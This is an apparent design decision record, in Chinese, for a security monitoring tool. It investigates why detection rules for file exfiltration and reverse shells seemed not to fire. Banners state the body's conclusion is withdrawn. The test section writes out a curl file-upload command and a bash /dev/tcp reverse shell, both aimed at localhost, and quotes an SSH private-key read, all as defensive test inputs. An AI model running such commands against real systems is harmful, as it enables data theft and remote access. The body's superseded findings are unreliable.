# ADR-0279：`command_egress_with_file` 在两次特定实验里未触发（结论已更正）

> **⚠️ 全文结论作废（2026-11-23，ADR-0281）**：`rule3` 与 `rule3b` **各有 1 条告警**，
> 规则正是 `hard.command_egress_with_file` + `hard.command_reverse_shell`。
> **"零告警"是因为我在告警写入落盘之前就查询了。**
> **所以本文的"未触发"不是规则问题，是查询时机问题。**


> **⚠️ 结论已更正（2026-11-23，ADR-0280）**：扫全部本地采集的告警，
> **四条命令行规则全部触发过**——`command_credential_read` **8 次**、
> `command_egress_with_file` **2 次**、`command_destructive_root` **1 次**、
> `command_reverse_shell` **1 次**。
>
> **所以本文的"未触发"只描述了我那一次特定实验**（`rule3`/`rule3b`），
> **不能推广为"规则不工作"**。规则在历史采集里是有效的。
>
> **那两次实验为何不触发仍未查明**——但已知不是"规则失效"。



- **状态**：Accepted（2026-11-23），**未解问题**
- **相关**：ADR-0278（`command_credential_read` 端到端有效）、0230（规则实现）
- **决策类型**：失败记录

## 1. 实验

一次 `record -c bash` 采集期间执行：

```bash
echo "test" > /tmp/rule3/payload.txt
curl -s -d @/tmp/rule3/payload.txt http://127.0.0.1:1/
bash -i >& /dev/tcp/127.0.0.1/1 0>&1
```

**意图**：验证 `hard.command_egress_with_file` 与 `hard.command_reverse_shell`。

## 2. 结果：零告警

`responsibility_alerts` 表为空（0 条）。

**而命令行被完整捕获**：

```
bash -c echo "test" > /tmp/rule3/payload.txt; curl -s -d @/tmp/rule3/payload.txt http://127.0.0.1:1/ …
curl -s -d @/tmp/rule3/payload.txt http://127.0.0.1:1/
```

**checkpoint 的 `actions` 里这些 action 的 `outcome` 是 `succeeded`、`syscall_ret` 是 0。**

## 3. 规则逻辑本身是对的

用**完全相同的命令**跑单元测试：

```rust
let cmd = r#"bash -c echo "test" > /tmp/rule3/payload.txt; curl -s -d @/tmp/rule3/payload.txt http://127.0.0.1:1/ 2>/dev/null"#;
deterministic_dangerous_commands(&[exec_action(cmd)])
// → ["hard.command_egress_with_file"]
```

**触发。**

**而 `curl -s -d @/tmp/...` 满足全部条件**：含 `curl `、含 `-d @`、`outcome != Failed`。

## 4. 所以问题在规则之外

**三种可能**（均未验证）：

1. `deterministic_dangerous_commands(&self.actions)` 收到的 `self.actions` **不含**那条 curl；
2. `HardViolation` observation 产生了，但在 `aggregate_final_decision` 之前被丢弃；
3. 那次采集的 `frozen-analysis` 阶段未跑（虽然 checkpoint 存在）。

## 5. 与 ADR-0278 的对比

| 采集 | 命令 | 告警 |
|---|---|---|
| `rule-e2e3` | `head -1 ~/.ssh/id_ed25519` | ✅ **1 条 Unsafe**，`reasoning` 含 `hard.command_credential_read` |
| `rule3` | `curl -d @file` + `/dev/tcp/` | ❌ **0 条** |

**同样的采集参数（`-c bash`）、同样的验证方法，结果不同。**

**所以这不是"规则不工作"，而是"某条件下不工作"——而未定位到条件。**

## 6. 诚实边界

1. **未查明原因**（§4 的三个可能都未验证）。
2. **只跑了一次 `rule3`**——可能偶发。
3. **`/dev/tcp/` 的 `bash -i` 也零告警**，同样未解释。
4. **未对比两次采集的 `self.actions` 大小**。
5. **ADR-0278 的结论仍然成立**（`command_credential_read` 确实触发过），但**不能推广为"四条规则都有效"**。

## 7. ~~这修正了 ADR-0278 的适用范围~~ **已更正**

**原判断"四条规则里只有 1 条被真实验证"是错的**（ADR-0280）：
**四条全部在历史采集里触发过**（8/2/1/1 次）。

**本文的观察只说明"我那两次实验没触发"，不说明"规则不工作"。**

## 8. 下一步

1. **重跑 `rule3` 场景**，确认是否偶发（§6 第 2 条）；
2. 若稳定不触发，对比两次采集的 `self.actions`。

**第 1 条成本低（70 秒），应先做。**

## 9. Confirmation

- 零告警：§2。
- 规则单测通过：§3。
- 与 0278 的差异：§5。
